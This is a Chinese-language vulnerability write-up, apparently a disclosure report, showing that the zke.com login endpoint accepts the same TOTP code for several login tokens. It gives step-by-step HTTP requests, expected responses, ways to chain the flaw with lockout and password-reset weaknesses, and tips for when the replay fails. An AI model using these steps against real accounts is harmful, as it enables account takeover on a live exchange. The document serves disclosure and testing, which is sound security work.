# zke.com confirm_login TOTP 非一次性（同一码可对多枚 login token 复用）

## 1. 结论
`POST /fe-ex-api/user/confirm_login` 的第二因子校验是**无状态**的：
- 只校验 `googleCode` 是否落在当前时间步的 ±1 窗口；
- 不记录"该码已使用"，也不把码与 `login token` 绑定；
- 因此同一 6 位码可以先后确认任意多枚同账号的 login token。

对照事实：`login token` 是一次性的——成功 confirm 后同一 token 再投返回
`{"code":100210,"msg":"invalid token"}`；窗口边界 t-1 / t+1 接受，t-2 / t+2 拒绝。

## 2. 前置
- 一个自控账号，已绑定 Google Authenticator，且掌握 seed；
- `login_in` 需要新鲜 Cloudflare Turnstile token（`cloudFlareToken`）；
- 知道当前 TOTP 码（实战中等价于已观察/拦截到受害者的一次验证码）；
- 有效期约 90s（±1 步）。

## 3. 复现
```http
### 1) 第一枚 login token
POST /fe-ex-api/encrypt/user/login_in HTTP/1.1
Host: www.zke.com
Content-Type: application/json

{"mobileNumber":"<account>","loginPword":"<base64(RSA_PKCS1v15(口令))>","verificationType":"3","cloudFlareToken":"<fresh turnstile>","uaTime":"YYYY-MM-DD HH:mm:ss","token":""}
→ {"code":0,"data":{"token":"<T1>","googleAuth":"1"}}

### 2) 同一账号再铸一枚（可并存）
POST /fe-ex-api/encrypt/user/login_in  （新 Turnstile）
→ {"code":0,"data":{"token":"<T2>"}}

### 3) T1 用当前码确认
POST /fe-ex-api/user/confirm_login HTTP/1.1
Host: www.zke.com
exchange-token: <T1>
Content-Type: application/json

{"token":"<T1>","googleCode":"<CODE>"}
→ {"code":0,"msg":"success","data":null}

### 4) 同一 CODE 立刻确认 T2
POST /fe-ex-api/user/confirm_login
exchange-token: <T2>
{"token":"<T2>","googleCode":"<CODE>"}
→ {"code":0,"msg":"success","data":null}     ← 成立
```

## 4. 判据与对照
| 测试 | 期望 |
|---|---|
| 同码确认 T1、T2 | 均 `code 0 success`（成立） |
| 已成功的 token 再提交 | `100210 invalid token`（token 一次性） |
| t-1 / t+1 的码 | 接受 |
| t-2 / t+2 的码 | 拒绝 |

## 5. 影响与组合
- medium 偏 low：单纯重放需要先在 ~90s 内拿到受害者的一次码；
- 但**不需要受害者重复操作**——口令侧的锁定键取邮箱原始字符串，大小写变体可绕过 5 次上限、反复铸 login token（见同库 `zke-login-lockout-email-case-variant-bypass-anon-dos`）；
- 同一"码不消费"根因在资金密码重置上也成立：`/fe-ex-api/encrypt/v4/capital_password/reset` 同一 googleCode 连发 3 次均 code 0（见同库 `zke-capital-password-6digit-no-ratelimit-oracle-totp-replay`，那条讲的是资金密码强度，本条讲登录 2FA，两者入口不同、不重复）。

## 6. 失败时的常见原因
1. 两次提交跨了 30s 步 → 服务端窗口已换，重算码重试（≤90s 内完成）。
2. 误用同一 token 测两次 → 得到 100210，会误判为"码被消费"。
3. `exchange-token` 头与 body 的 `token` 不一致 → 请求被拒。
4. 账号未完成 GA 绑定（`googleAuth` 不为 1）。
5. Turnstile 过期 → 重新取票再 login_in。